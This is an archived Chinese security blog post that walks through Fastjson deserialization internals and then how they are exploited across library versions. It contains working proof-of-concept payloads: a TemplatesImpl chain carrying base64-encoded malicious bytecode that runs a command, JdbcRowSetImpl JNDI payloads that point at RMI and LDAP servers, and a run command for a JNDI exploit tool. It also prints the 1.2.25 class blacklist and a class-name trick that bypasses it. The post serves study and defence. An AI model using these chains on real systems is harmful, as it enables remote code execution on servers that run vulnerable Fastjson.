---
title: Java安全 - FastJson系列详解
author: Zjacky
blog_name: Zjacky Blog
blog_url: https://zjackky.github.io/
source_url: https://zjackky.github.io/post/Fastjson%E7%B3%BB%E5%88%97%E8%AF%A6%E8%A7%A3.html
published_at: '2023-12-11'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- Zjacky
- Java安全
summary: ‍ Fastjson简介Fastjson是Alibaba开发的Java语言编写的高性能JSON库，用于将数据在JSON和Java Object之间互相转换，提供两个主要接口JSON.toJSONString和JSON.parseObject/JSON.parse来分别实现序列化和反序列化操作。
  使用Fastjson进行...
license: 版权归原作者所有
content_hash: sha256:6054c5f6f029bd44bd05d69a72dc34bc49f4be97f56c31d040c6d4f52462a836
---

> **原文标题**：Java安全 - FastJson系列详解
> **作者 / 博客**：Zjacky（[Zjacky Blog](https://zjackky.github.io/)）
> **原文链接**：<https://zjackky.github.io/post/Fastjson%E7%B3%BB%E5%88%97%E8%AF%A6%E8%A7%A3.html>
> **发布日期**：2023-12-11 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

‍

# Fastjson

## 简介

Fastjson是Alibaba开发的Java语言编写的高性能JSON库，用于将数据在JSON和Java Object之间互相转换，提供两个主要接口JSON.toJSONString和JSON.parseObject/JSON.parse来分别实现序列化和反序列化操作。

## 使用Fastjson进行序列化和反序列化

‍

定义的一个学生类，其中包含两个属性及其getter/setter方法，还有类的构造函数

```java
public class Student {
    private String name;
    private int age;

    public Student() {
        System.out.println("构造函数");
    }

    public String getName() {
        System.out.println("getName");
        return name;
    }

    public void setName(String name) {
        System.out.println("setName");
        this.name = name;
    }

    public int getAge() {
        System.out.println("getAge");
        return age;
    }

    public void setAge(int age) {
        System.out.println("setAge");
        this.age = age;
    }
}
```

调用JSON.toJsonString()来序列化Student类对象

```java
public class FJTest {
    public static void main(String[] args){

        Student student = new Student();
        student.setName("zjacky");
        student.setAge(20);
        String jsonstring = JSON.toJSONString(student); //, SerializerFeature.WriteClassName
        System.out.println(jsonstring);

    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130677.png)

​

反序列化

```java
public class FJTest {
    public static void main(String[] args){

        Student xiaoming = JSON.parseObject("{\"age\":20,\"name\":\"zzzjjjjaaaacccckkkkkyyyy\"}",Student.class);
        System.out.println("Name: "+xiaoming.getName());
        System.out.println("Age: "+xiaoming.getAge());

    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130119.png)

​

其实这里的反序列化也很简单，我的序列化字符串经过JSON.parseObject()处理后会实例化我的Student类然后触发了构造函数，然后以此调用了set方法来给我们这个对象当中的属性进行赋值也就是单纯一个反序列化他就会这么执行

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130240.png)

​

这就是fastjson的反序列化

‍

那么这里就存在一个问题了

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130380.png)

​

其实很好理解，就是我要反序列化的类的属性名跟json的key对应的字段名是一样的 ，所以就可以用直接类的映射来填入即可，name 跟age是类的属性名，json字符串也是name跟age

‍

## @type是什么？

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130635.png)

​

```java
package org.example;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
import java.io.IOException;
import java.io.IOException;

public class Main {
    public static void main(String[] args) throws IOException {

        String json = " {\"@type\":\"java.lang.Runtime\",\"@type\":\"java.lang.Runtime\",\" @type\":\"java.lang.Runtime\"}";
            ParserConfig.getGlobalInstance().addAccept("java.lang");
            Runtime runtime = (Runtime) JSON.parseObject(json,
                    Object.class);
            runtime.exec("calc.exe");

            }
    }
```

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130794.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130042.png)

​

‍

## SerializerFeature.WriteClassName(序列化)

在序列化的时候oJSONString()还有一个参数 叫SerializerFeature.WriteClassName

SerializerFeature.WriteClassName，是JSON.toJSONString()中的一个设置属性值，设置之后在序列化的时候会多写入一个@type，即写上被序列化的类名，type可以指定反序列化的类，并且调用其getter/setter/is方法。 Fastjson接受的JSON可以通过@type字段来指定该JSON应当还原成何种类型的对象，在反序列化的时候方便操作

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130184.png)

​

如图

```java
public class FJTest {
    public static void main(String[] args){

        Student student = new Student();
        student.setName("zjacky");
        student.setAge(20);
        String jsonstring = JSON.toJSONString(student, SerializerFeature.WriteClassName); //
        System.out.println(jsonstring);

    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130325.png)

​

‍

## Feature.SupportNonPublicField(反序列化)

如果需要还原出private属性的话，还需要在JSON.parseObject/JSON.parse中加上Feature.SupportNonPublicField参数。

啥意思呢？其实就是说它能够获取到私有变量的值

比如写如下demo

这里的age和name都是私有的，我们能通过刚才上述的JSON.parseObject(“{"age":20,"name":"zzzjjjjaaaacccckkkkkyyyy"}”,Student.class); 这个反序列化能够得到age是因为存在setage这个方法进行了设置，如果这里我吧setage方法删掉 看下代码

```java
package fastjson;
public class Student {
    private String name;
    private int age;

    public Student() {
        System.out.println("构造函数");
    }

    public String getName() {
        System.out.println("getName");
        return name;
    }

    public void setName(String name) {
        System.out.println("setName");
        this.name = name;
    }

    public int getAge() {
        System.out.println("getAge");
        return age;
    }

//    public void setAge(int age) {
//        System.out.println("setAge");
//        this.age = age;
//    }
}
```

这里再进行一次反序列化

```java
public class FJTest {
    public static void main(String[] args){

        Student xiaoming = JSON.parseObject("{\"age\":20,\"name\":\"zzzjjjjaaaacccckkkkkyyyy\"}",Student.class);
        System.out.println("Name: "+xiaoming.getName());
        System.out.println("Age: "+xiaoming.getAge());

    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130480.png)

​

我们获取到的是 初始化的值 为0

但是这里我们加上 Feature.SupportNonPublicField 即可获得该私有变量

```java
package fastjson;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.serializer.SerializerFeature;

public class FJTest {
    public static void main(String[] args){

        Student xiaoming = JSON.parseObject("{\"age\":20,\"name\":\"zzzjjjjaaaacccckkkkkyyyy\"}",Student.class, Feature.SupportNonPublicField);
        System.out.println("Name: "+xiaoming.getName());
        System.out.println("Age: "+xiaoming.getAge());

    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130656.png)

​

也就是说，若想让传给JSON.parseObject()进行反序列化的JSON内容指向的对象类中的私有变量成功还原出来，则需要在调用JSON.parseObject()时加上Feature.SupportNonPublicField这个属性设置才行。

‍

## 反序列化时几种类型设置的比较

再来看下parseObject()的指定或不指定反序列化类型之间的差异

由于Fastjson反序列化漏洞的利用只和包含了@type的JSON数据有关，因此这里我们只对序列化时设置了SerializerFeature.WriteClassName即含有@type指定反序列化类型的JSON数据进行反序列化

如下demo

Student类，添加两个private成员变量，且所有的私有成员变量都不定义setter方法

```java
package fastjson;

public class Student {
    private String name;
    private int age;
    private String address;
    private String sex;

    public Student() {
        System.out.println("构造函数");
    }

    public String getName() {
        System.out.println("getName");
        return name;
    }

    public int getAge() {
        System.out.println("getAge");
        return age;
    }

    public String getAddress() {
        System.out.println("getAddress");
        return address;
    }

    public String getsex() {
        System.out.println("getsex");
        return sex;
    }
}
```

我序列化出来的值为

```java
{"@type":"fastjson.Student","age":20,"name":"zjacky","sex":"男"}
```

##### 未设置Feature.SupportNonPublicField

反序列化

```java
public class UnSerFJTest {
    public static void main(String[] args){

        String jsonstring = "{\"@type\":\"fastjson.Student\",\"age\":20,\"name\":\"zjacky\",\"sex\":\"男\"}";
        Object obj = JSON.parseObject(jsonstring, Student.class);
        System.out.println(obj);
        System.out.println(obj.getClass().getName());
    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130840.png)

​

‍

##### 设置Feature.SupportNonPublicField

```java
public class UnSerFJTest {
    public static void main(String[] args){

        String jsonstring = "{\"@type\":\"fastjson.Student\",\"age\":20,\"name\":\"zjacky\",\"sex\":\"男\"}";
        Object obj = JSON.parseObject(jsonstring, Student.class, Feature.SupportNonPublicField);
        System.out.println(obj);
        System.out.println(obj.getClass().getName());
    }
}
```

输出，发现和未设置Feature.SupportNonPublicField的是一致的：

## 小结一下

根据前面的结果，有如下结论：

- 当反序列化为`JSON.parseObject(*)`​形式即未指定class时，会调用反序列化得到的类的构造函数、所有属性的getter方法、JSON里面的非私有属性的setter方法，其中properties属性的getter方法调用了两次；
- 当反序列化为`JSON.parseObject(*,*.class)`​形式即指定class时，只调用反序列化得到的类的构造函数、JSON里面的非私有属性的setter方法、properties属性的getter方法；
- 当反序列化为`JSON.parseObject(*)`​形式即未指定class进行反序列化时得到的都是JSONObject类对象，而只要指定了class即`JSON.parseObject(*,*.class)`​形式得到的都是特定的Student类；

‍

## parse与parseObject区别

FastJson中的 parse() 和 parseObject()方法都可以用来将JSON字符串反序列化成Java对象，parseObject() 本质上也是调用 parse() 进行反序列化的。但是 parseObject() 会额外的将Java对象转为 JSONObject对象，即 JSON.toJSON()。所以进行反序列化时的细节区别在于，parse() 会识别并调用目标类的 setter 方法及某些特定条件的 getter 方法，而 parseObject() 由于多执行了 JSON.toJSON(obj)，所以在处理过程中会调用反序列化目标类的所有 setter 和 getter 方法。

```java
//序列化
String text = JSON.toJSONString(obj);

//反序列化
VO vo = JSON.parse();  //解析为JSONObject类型或者JSONArray类型
VO vo = JSON.parseObject("{...}");  //JSON文本解析成JSONObject类型
VO vo = JSON.parseObject("{...}", VO.class);  //JSON文本解析成VO.class类
```

可以推测出在反序列化过程中，会`parse()`​先调用@type标识的类的构造函数，然后再调用setter给对象赋值。

而parseObject()方法会同时调用所有的setter和getter

‍

## 漏洞原理

通过Fastjson反序列化漏洞，攻击者可以传入一个恶意构造的JSON内容，程序对其进行反序列化后得到恶意类并执行了恶意类中的恶意函数，进而导致代码执行。

‍

## getter setter条件

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130997.png)

​

‍

## 如何才能够反序列化出恶意类呢

由前面demo知道，Fastjson使用parseObject()/parse()进行反序列化的时候可以指定类型。如果指定的类型太大，包含太多子类，就有利用空间了。例如，如果指定类型为Object或JSONObject，则可以反序列化出来任意类。例如代码写`Object o = JSON.parseObject(poc,Object.class)`​就可以反序列化出Object类或其任意子类，而Object又是任意类的父类，所以就可以反序列化出所有类。

‍

看如下案例 一个java bean类

```java
import java.io.IOException;

public class Calc {
    public String calc;

    public Calc() {
        System.out.println("调用了构造函数");
    }

    public String getCalc() {
        System.out.println("调用了getter");
        return calc;
    }

    public void setCalc(String calc) throws IOException {
        this.calc = calc;
        Runtime.getRuntime().exec("calc");
        System.out.println("调用了setter");
    }
}
```

序列化

```java
public class SerFJTest {
    public static void main(String[] args) throws IOException {
        Calc calc = new Calc();
        calc.setCalc("zjacky");
        String jsonstring = JSON.toJSONString(calc, SerializerFeature.WriteClassName); //
        System.out.println(jsonstring);
    }
}

//  {"@type":"fastjson.Calc","calc":"zjacky"}
```

反序列化

```java
import com.alibaba.fastjson.JSON;

public class Fastjson_Test {
    public static void main(String[] args) {
        String JSON_Calc = "{\"@type\":\"Calc\",\"calc\":\"Faster\"}";
        System.out.println(JSON.parseObject(JSON_Calc));
    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130122.png)

​

成功执行了setter中的恶意代码。因此，只要我们能找到一个合适的Java Bean，其setter或getter存在可控参数，则有可能造成任意命令执行。

‍

总结出一句话就是 fastjson他反序列化的时候会去找到@type这个指定类的全部属性的seter geter方法来进行自动调用，也就是说如果存在一个可控的指定类，以及这个指定类中存在可控的set get方法，就可以通过这个fastjson去调用set方法去达到任意命令执行

‍

参考

<https://www.mi1k7ea.com/2019/11/03/Fastjson%E7%B3%BB%E5%88%97%E4%B8%80%E2%80%94%E2%80%94%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E%E5%9F%BA%E6%9C%AC%E5%8E%9F%E7%90%86/#%E6%9C%AA%E8%AE%BE%E7%BD%AEFeature-SupportNonPublicField>

<https://goodapple.top/archives/832>

‍

‍

## Fastjson各版本漏洞绕过分析

### fastjson<=1.2.24

配置

```java
<dependencies>
    <dependency>
        <groupId>com.alibaba</groupId>
        <artifactId>fastjson</artifactId>
        <version>1.2.23</version>
    </dependency>
</dependencies>
```

在小于fastjson1.2.22-1.2.24版本中有两条利用链。

1. JNDI `com.sun.rowset.JdbcRowSetImpl`​
2. JDK7u21 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`​

#### TemplatesImpl链(JDK7u21)

条件苛刻

1. 服务端使用parseObject()时，必须使用如下格式才能触发漏洞：`JSON.parseObject(input, Object.class, Feature.SupportNonPublicField)`​
2. 服务端使用parse()时，需要`JSON.parse(text1,Feature.SupportNonPublicField)`​

##### 漏洞静态分析

后半条链子是(CC3) JDK7u21 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`​

<https://blog.csdn.net/solitudi/article/details/119082164>

首先参考Y4的博客了解到 defineClass的使用

```java
public class TouchFile{

    public TouchFile() throws Exception {
        Runtime.getRuntime().exec("calc");
    }

}
```

存在一个构造方法，构造方法中存在命令执行

把它编译成字节码后再base64运行

```java
Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
defineClass.setAccessible(true);
byte[] code =Base64.getDecoder().decode("yv66vgAAADQAHwoABgASCgATABQIABUKABMAFgcAFwcAGAEABjxpbml0PgEAAygpVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBABJMb2NhbFZhcmlhYmxlVGFibGUBAAR0aGlzAQASTG9yZy9leGFtcGxlL1Rlc3Q7AQAKRXhjZXB0aW9ucwcAGQEAClNvdXJjZUZpbGUBAAlUZXN0LmphdmEMAAcACAcAGgwAGwAcAQAEY2FsYwwAHQAeAQAQb3JnL2V4YW1wbGUvVGVzdAEAEGphdmEvbGFuZy9PYmplY3QBABNqYXZhL2xhbmcvRXhjZXB0aW9uAQARamF2YS9sYW5nL1J1bnRpbWUBAApnZXRSdW50aW1lAQAVKClMamF2YS9sYW5nL1J1bnRpbWU7AQAEZXhlYwEAJyhMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9Qcm9jZXNzOwAhAAUABgAAAAAAAQABAAcACAACAAkAAABAAAIAAQAAAA4qtwABuAACEgO2AARXsQAAAAIACgAAAA4AAwAAAB0ABAAeAA0AHwALAAAADAABAAAADgAMAA0AAAAOAAAABAABAA8AAQAQAAAAAgAR");
Class yyds= (Class) defineClass.invoke(ClassLoader.getSystemClassLoader(), "Test", code, 0, code.length);
yyds.newInstance();
```

确实是可以弹出计算机的 (这里有点问题 之后在解决)

‍

也就是说如果能找到defineClass方法并且参数可控，那么就可以造成RCE了，那么于是乎这条链子的作者在`rt.jar`​中找到了defineClass

`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.TransletClassLoader.defineClass()`​

```java
Class defineClass(final byte[] b) {
            return defineClass(null, b, 0, b.length);
        }
```

但是在实际场景中，因为defineClass方法作用域却是不开放的(就是并不是public方法，所以需要找谁去调用了他)，所以我们很很难直接利用到它

所以我们要去找谁调用了这个`defineClass`​函数 ，于是找到了`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl#defineTransletClasses()`​

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130293.png)

​

这里 `_bytecodes`​ 不能为空

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130513.png)

​

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130642.png)

​

‍

‍

这里会将我们的`_bytecodes`​加载进`_class`​这个当中，所以这里就要传我们的`_bytecodes`​

‍

在往上跟

于是找到了`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.getTransletInstance()`​

TemplatesImpl中`_bytecodes`​属性中存放着手工编写的字节码，并在其调用`getTransletInstance()`​方法时会加载该字节码到JVM中获取到字节码中的类并调用newInstance()创建该类的实例，如果`_bytecodes`​为可控的并且能找到一条触发getTransletInstance()方法的调用链，那么rce不就有了嘛。

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130772.png)

​

在这里 455 行里头会把_class进行实例化从而会执行这个实例化所调用的静态方法和构造方法

当看完上述代码 你是否存在以下几个疑问？

1. `_class`​ 这玩意在451行的时候是为空才能进入，为啥后面455又有内容了呢？ ->因为根本没传`_class`​ 而是在451行通过`_bytecodes`​进行传入的
2. 455行会去进行强制类型转换为`AbstractTranslet`​类，那我们是不是要传该类进来呢？
3. 我的`_name`​不能为空啊，不然的话就会返回null

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130952.png)

​

‍

再往上跟

于是找到了`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.newTransformer()`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130075.png)

​

再继续往上跟就找到了

`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.getOutputProperties()`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130231.png)

​

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130362.png)

​

‍

```java
TemplatesImpl#getOutputProperties() ->
TemplatesImpl#newTransformer() ->
TemplatesImpl#getTransletInstance() ->
TemplatesImpl#defineTransletClasses() ->
TransletClassLoader#defineClass()
```

‍

这里其实还有一个疑问，那就是传入的get方法难道不是叫`get_outputProperties`​吗？

其实这里在fastjson中会有一个特殊的处理

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130531.png)

​

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130753.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130941.png)

​

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130090.png)

​

‍

整条TemplatesImpl链就跟完了

先贴出poc

```java
// Main.java
package org.example;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;
import com.sun.rowset.JdbcRowSetImpl;
public class Jdbc {
    public static void main(String[] args) throws Exception {
        final String NASTY_CLASS = "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl";
        String evilCode_base64 = "yv66vgAAADQAJAoABwAWCgAXABgIABkKABcAGgcAGwoABQAWBwAcAQAGPGluaXQ+AQADKClWAQAEQ29kZQEAD0xpbmVOdW1iZXJUYWJsZQEACkV4Y2VwdGlvbnMHAB0BAAl0cmFuc2Zvcm0BAHIoTGNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9ET007W0xjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL3NlcmlhbGl6ZXIvU2VyaWFsaXphdGlvbkhhbmRsZXI7KVYHAB4BAKYoTGNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9ET007TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvZHRtL0RUTUF4aXNJdGVyYXRvcjtMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOylWAQAEbWFpbgEAFihbTGphdmEvbGFuZy9TdHJpbmc7KVYBAApTb3VyY2VGaWxlAQAMUGF5bG9hZC5qYXZhDAAIAAkHAB8MACAAIQEABGNhbGMMACIAIwEAE29yZy9leGFtcGxlL1BheWxvYWQBAEBjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvcnVudGltZS9BYnN0cmFjdFRyYW5zbGV0AQATamF2YS9pby9JT0V4Y2VwdGlvbgEAOWNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9UcmFuc2xldEV4Y2VwdGlvbgEAEWphdmEvbGFuZy9SdW50aW1lAQAKZ2V0UnVudGltZQEAFSgpTGphdmEvbGFuZy9SdW50aW1lOwEABGV4ZWMBACcoTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvUHJvY2VzczsAIQAFAAcAAAAAAAQAAQAIAAkAAgAKAAAALgACAAEAAAAOKrcAAbgAAhIDtgAEV7EAAAABAAsAAAAOAAMAAAANAAQADgANAA8ADAAAAAQAAQANAAEADgAPAAIACgAAABkAAAADAAAAAbEAAAABAAsAAAAGAAEAAAAUAAwAAAAEAAEAEAABAA4AEQACAAoAAAAZAAAABAAAAAGxAAAAAQALAAAABgABAAAAGQAMAAAABAABABAACQASABMAAgAKAAAAJQACAAIAAAAJuwAFWbcABkyxAAAAAQALAAAACgACAAAAHAAIAB0ADAAAAAQAAQANAAEAFAAAAAIAFQ==";
                String payload =  "{\"@type\":\"" + NASTY_CLASS + "\",\"_bytecodes\":[\"" + evilCode_base64 + "\"],'_name':'asd','_tfactory':{ },\"_outputProperties\":{ }," + "\"_version\":\"1.0\",\"allowedProtocols\":\"all\"}\n";

        JSON.parse(payload, Feature.SupportNonPublicField);
    }
}

// Payload.java 把恶意类 将其编译为.class文件后进行base64编码即可
package org.example;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

import java.io.IOException;

public class Payload extends AbstractTranslet {

    public Payload() throws IOException{
        Runtime.getRuntime().exec("calc");
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }

    public static void main(String[] args) throws IOException {
        Payload payload = new Payload();
    }
}
```

‍

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130208.png)

​

##### 小结一下 TemplatesImpl 链

其实就是在fastjson的反序列化当中在autotype开启下，去寻找了templateslmpl这条链子，这条链子的一些初始化属性的get方法可以拼接到后续的jdk7u21的后半段链子当中然后通过defineClass来加载的恶意字节码来达到RCE的效果

‍

动态分析一下 在这里打下断点`com.alibaba.fastjson.serializer.ObjectArrayCodec#deserialze`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130372.png)

​

在153行的地方将`_bytecodes`​的内容作为参数 传入`parseArray()`​中

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130824.png)

​

然后再这里调用了反序列化器进行反序列化

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130002.png)

​

然后就会走到这个逻辑

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130245.png)

​

重点就是这段代码

```java
byte[] bytes = lexer.bytesValue();
```

调用lexer.bytesValue获取bytes

这里对数据进行base64解码处理，将bytes数据返回。所以`_bytecodes`​需要进行base64编码。

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130480.png)

​

然后后续就是链子了

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130607.png)

​

‍

‍

‍

‍

‍

##### 参考链接

- <https://forum.butian.net/share/1092>
- <https://www.cnblogs.com/akka1/p/16138460.html>
- <https://y4er.com/posts/fastjson-learn/>
- <https://www.cnblogs.com/nice0e3/p/14601670.html#>

‍

#### JdbcRowSetImpl链(JNDI)

问题出在`JdbcRowSetImpl#setDataSourceName`​和`JdbcRowSetImpl#setAutoCommit`​方法中存在可控的参数

首先在`com.sun.rowset.JdbcRowSetImpl`​存在`setAutoCommit`​ 方法

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130731.png)

​

在this.conn为空的情况下会调用`this.connect();`​ 方法 跟进一下

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130858.png)

​

这个的话很明显的一个lookup函数配合JNDI

```java
InitialContext var1 = new InitialContext();
DataSource var2 = (DataSource)var1.lookup(this.getDataSourceName());
```

那只要保证`this.getDataSourceName() != null`​ 就可以触发这个JNDI了，所以建立一个小Demo

```java
package org.example;

import com.sun.rowset.JdbcRowSetImpl;
public class Jdbc {
    public static void main(String[] args) throws Exception {
        JdbcRowSetImpl JdbcRowSetImpl_inc = new JdbcRowSetImpl();
        JdbcRowSetImpl_inc.setDataSourceName("rmi://127.0.0.1:1099/7nt2gi"
        );
        JdbcRowSetImpl_inc.setAutoCommit(true);
    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130115.png)

​

这里的rmi是通过这个jndi利用工具起的

```bash
D:\Environment-Java\jdk1.8.0_65\bin\java.exe -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -A 127.0.0.1 -C "calc"
```

‍

另一个函数就是`setDataSourceName`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130374.png)

​

‍

他会调用父类的`setDataSourceName`​然后去设置`dataSource`​参数

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130514.png)

​

而lookup函数的参数其实就是datasource这个参数

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130637.png)

​

但其实都是有限制的

在以下三种反序列化中均可使用，JDK版本限制和JNDI类似

##### RMI+JNDI

JDK版本为`JDK8u_65`​

```java
import com.alibaba.fastjson.JSON;

public class Fastjson_Jdbc_RMI {
    public static void main(String[] args) {
        String payload = "{" +
                "\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"," +
                "\"dataSourceName\":\"rmi://127.0.0.1:1099/badClassName\", " +
                "\"autoCommit\":true" +
                "}";
        JSON.parse(payload);
    }
}
```

‍

##### LDAP+JNDI

JDK版本为`JDK8u_181`​

```java
import com.alibaba.fastjson.JSON;

public class Fastjson_Jdbc_LDAP {
    public static void main(String[] args) {
        String payload = "{" +
                "\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"," +
                "\"dataSourceName\":\"ldap://127.0.0.1:9999/EXP\", " +
                "\"autoCommit\":true" +
                "}";
        JSON.parse(payload);
    }
}
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130825.png)

​

‍

‍

### fastjson 1.2.25 - 1.2.41

‍

#### 黑白名单的绕过

在fastjson自爆1.2.24版本的反序列化漏洞后，1.2.25版本就加入了黑白名单机制

执行了上述代码后 会提示你`autoType is not support`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130951.png)

​

我们可以查看 `com.alibaba.fastjson.parser.ParseConfig`​的源码可以看到加入了黑名单字眼

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130138.png)

​

具体为

```xml
bsh
com.mchange
com.sun.
java.lang.Thread
java.net.Socket
java.rmi
javax.xml
org.apache.bcel
org.apache.commons.beanutils
org.apache.commons.collections.Transformer
org.apache.commons.collections.functors
org.apache.commons.collections4.comparators
org.apache.commons.fileupload,org.apache.myfaces.context.servlet
org.apache.tomcat
org.apache.wicket.util
org.codehaus.groovy.runtime
org.hibernate
org.jboss,org.mozilla.javascript
org.python.core
org.springframework
```

我们去看一下`checkAutoType()`​方法

‍

如果是`autoTypeSupport`​ 开启了为true 就会去将@type的类去匹配白名单，如果匹配到了白名单就用`TypeUtils.loadClass`​ 去加载这个类

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130359.png)

​

然后如果不是白名单，就去匹配黑名单，匹配到了黑名单就会返回 `autoType is not support`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130491.png)

​

‍

如果没开`autoTypeSupport`​ 他就会先去匹配黑名单，是黑名单里头的就 `autoType is not support`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130652.png)

​

如果匹配不到黑名单，那么就匹配白名单，存在就加载，不存在就说匹配不到

最后如果要反序列化的类和黑白名单都未匹配时，只有开启了autoType或者expectClass不为空也就是指定了Class对象时才会调用TypeUtils.loadClass加载，否则fastjson会默认禁止加载该类 。

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130777.png)

​

‍

我们跟进一下这里的loadClass方法

然后这里有一个很奇怪的写法导致了问题的产生，

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130901.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130043.png)

​

- 如果以`[`​开头则去掉`[`​后进行类加载（在之前Fastjson已经判断过是否为数组了，实际走不到这一步）
- 如果以`L`​开头，以`;`​结尾，则去掉开头和结尾进行类加载
- ‍

所以在1.2.41之前就可以利用上述的处理机制来绕过黑白名单的限制

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131130184.png)

​

Fastjson默认AutoTypeSupport为`False`​（默认开启白名单机制），需要通过服务端使用以下代码手动关闭，这一点是高版本一个难以绕过的地方。

```java
ParserConfig.getGlobalInstance().addAccept("org.example.,org.javaweb.");
ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
